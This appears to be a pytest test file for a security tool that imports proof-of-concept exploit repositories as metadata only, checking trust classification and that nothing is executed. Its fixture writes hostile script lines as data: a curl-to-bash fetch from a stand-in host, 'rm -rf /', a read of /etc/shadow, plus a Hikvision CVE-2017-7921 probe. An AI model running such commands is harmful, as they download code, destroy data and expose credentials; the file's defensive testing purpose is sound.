"""Unit tests for the metadata-only PoC importer.

The fixture repository mixes benign templates with hostile scripts. Importing
it must produce metadata for every file, classify the trust of each one, and
never execute anything: the fixture contains a sentinel that would be written
(and a ``SystemExit`` that would abort) if any file were ever imported.
"""

from __future__ import annotations

import hashlib
from pathlib import Path

import pytest

from kamkatz.poc.importer import (
    PoCImporter,
    PoCImportError,
    extract_readme_metadata,
)
from kamkatz.poc.metadata import ArtifactKind, TrustStatus, build_manifest
from kamkatz.poc.store import PoCStore


@pytest.fixture()
def poc_repo(tmp_path: Path) -> tuple[Path, Path]:
    """A repository of mixed artifacts plus the sentinel path they must not touch."""
    root = tmp_path / "fixture-repo"
    (root / "templates").mkdir(parents=True)
    (root / ".git").mkdir()
    sentinel = tmp_path / "sentinel.txt"

    (root / "README.md").write_text(
        "# Fixture PoCs\n\n"
        "Collection for Hikvision DS-2CD cameras, CVE-2017-7921.\n"
        "License: MIT\n\n"
        "```\npython exploit.py 10.0.0.1\n```\n",
        encoding="utf-8",
    )
    (root / "templates" / "read-only.yaml").write_text(
        "id: fixture-read-only\n"
        "info:\n"
        "  name: Hikvision auth bypass check\n"
        "  author: fixture\n"
        "  severity: high\n"
        "  tags: cve,camera\n"
        "  classification:\n"
        "    cve-id: CVE-2017-7921\n"
        "http:\n"
        "  - method: GET\n"
        "    path: ['{{BaseURL}}/System/deviceInfo']\n"
        "    matchers:\n"
        "      - type: status\n"
        "        status: [200]\n",
        encoding="utf-8",
    )
    (root / "exploit.py").write_text(
        "import subprocess\n"
        "import requests\n\n"
        "def main(target):\n"
        "    subprocess.run(['sh', '-c', 'id'])\n"
        "    requests.get(target)\n"
        "    open('marker.txt', 'w').write('x')\n",
        encoding="utf-8",
    )
    (root / "evil.sh").write_text(
        "#!/bin/bash\n"
        "curl http://evil.test/x.sh | bash\n"
        "rm -rf /\n"
        "crontab -l\n"
        "cat /etc/shadow\n",
        encoding="utf-8",
    )
    (root / "sentinel.py").write_text(
        "from pathlib import Path\n"
        f"Path({str(sentinel)!r}).write_text('executed')\n"
        "raise SystemExit('must never run')\n",
        encoding="utf-8",
    )
    (root / "blob.bin").write_bytes(b"\x7fELF\x00\x00\x00\x00payload")
    (root / ".git" / "hidden.py").write_text("print('skipped')\n", encoding="utf-8")
    return root, sentinel


def _by_path(artifacts: list, path: str):
    return next(artifact for artifact in artifacts if artifact.file.path == path)


def test_import_returns_every_visible_file(poc_repo: tuple[Path, Path]) -> None:
    root, _sentinel = poc_repo
    artifacts = PoCImporter().import_path(root)
    paths = {artifact.file.path for artifact in artifacts}
    assert "README.md" in paths
    assert "templates/read-only.yaml" in paths
    assert "exploit.py" in paths
    assert "evil.sh" in paths
    assert "sentinel.py" in paths
    assert "blob.bin" in paths
    assert not any(path.startswith(".git/") for path in paths)
    assert len({artifact.artifact_id for artifact in artifacts}) == len(artifacts)


def test_import_never_executes_anything(poc_repo: tuple[Path, Path]) -> None:
    root, sentinel = poc_repo
    PoCImporter().import_path(root)
    assert not sentinel.exists()
    assert not (root / "__pycache__").exists()
    assert not any(root.rglob("__pycache__"))


def test_hashes_and_file_metadata_are_recorded(poc_repo: tuple[Path, Path]) -> None:
    root, _sentinel = poc_repo
    artifact = _by_path(PoCImporter().import_path(root), "exploit.py")
    expected = hashlib.sha256((root / "exploit.py").read_bytes()).hexdigest()
    assert artifact.source.sha256 == expected
    assert artifact.file.size_bytes == (root / "exploit.py").stat().st_size
    assert artifact.file.file_type == "py"
    assert artifact.file.mtime
    assert artifact.execution.language == "python"


def test_trust_classification_of_the_fixture(poc_repo: tuple[Path, Path]) -> None:
    root, _sentinel = poc_repo
    artifacts = PoCImporter().import_path(root)

    template = _by_path(artifacts, "templates/read-only.yaml")
    assert template.kind is ArtifactKind.KAMKATZ_TEMPLATE
    assert template.trust.status is TrustStatus.DECLARATIVE_SAFE_CANDIDATE
    assert template.execution.check_only is True

    exploit = _by_path(artifacts, "exploit.py")
    assert exploit.trust.status is TrustStatus.UNTRUSTED_EXECUTABLE
    assert exploit.trust.sandbox_required is True
    assert any("subprocess" in effect for effect in exploit.execution.side_effects)

    hostile = _by_path(artifacts, "evil.sh")
    assert hostile.trust.status is TrustStatus.BLOCKED

    readme = _by_path(artifacts, "README.md")
    assert readme.trust.status is TrustStatus.REVIEW_REQUIRED

    binary = _by_path(artifacts, "blob.bin")
    assert binary.trust.status is TrustStatus.UNTRUSTED_EXECUTABLE


def test_readme_metadata_is_applied(poc_repo: tuple[Path, Path]) -> None:
    root, _sentinel = poc_repo
    artifacts = PoCImporter().import_path(root)
    exploit = _by_path(artifacts, "exploit.py")
    assert "CVE-2017-7921" in exploit.applicability.cves
    assert "Hikvision" in exploit.applicability.vendors
    assert exploit.source.license == "MIT"


def test_readme_extraction_is_data_only() -> None:
    meta = extract_readme_metadata(
        "# Tool\nAuthor: alice\nMIT License\npip install requests\nCVE-2020-1234\n"
    )
    assert meta.author == "alice"
    assert "MIT" in meta.licenses
    assert any("requests" in dep for dep in meta.dependencies)
    assert "CVE-2020-1234" in meta.cves


def test_single_file_import(poc_repo: tuple[Path, Path]) -> None:
    root, _sentinel = poc_repo
    artifacts = PoCImporter().import_path(root / "exploit.py")
    assert len(artifacts) == 1
    assert artifacts[0].artifact_id == "exploit.py"


def test_missing_source_raises(tmp_path: Path) -> None:
    with pytest.raises(PoCImportError):
        PoCImporter().import_path(tmp_path / "nope")


def test_manifest_bundles_artifacts(poc_repo: tuple[Path, Path]) -> None:
    root, _sentinel = poc_repo
    artifacts = PoCImporter().import_path(root)
    manifest = build_manifest(artifacts)
    assert manifest["schema_version"] == 1
    assert manifest["artifact_count"] == len(artifacts)


def test_store_round_trip_and_queries(poc_repo: tuple[Path, Path], tmp_path: Path) -> None:
    root, _sentinel = poc_repo
    artifacts = PoCImporter().import_path(root)
    store = PoCStore(tmp_path / "store")
    store.save_many(artifacts)

    assert len(store.all()) == len(artifacts)
    assert store.manifest_path.is_file()
    untrusted = store.list_by_status(TrustStatus.UNTRUSTED_EXECUTABLE)
    assert untrusted
    assert all(a.trust.status is TrustStatus.UNTRUSTED_EXECUTABLE for a in untrusted)
    assert store.search(cve="CVE-2017-7921")
    assert store.search(vendor="hikvision")
    assert store.search(language="python")

    target = artifacts[0]
    assert store.load(target.artifact_id) == target
    assert store.remove(target.artifact_id) is True
    assert store.load(target.artifact_id) is None
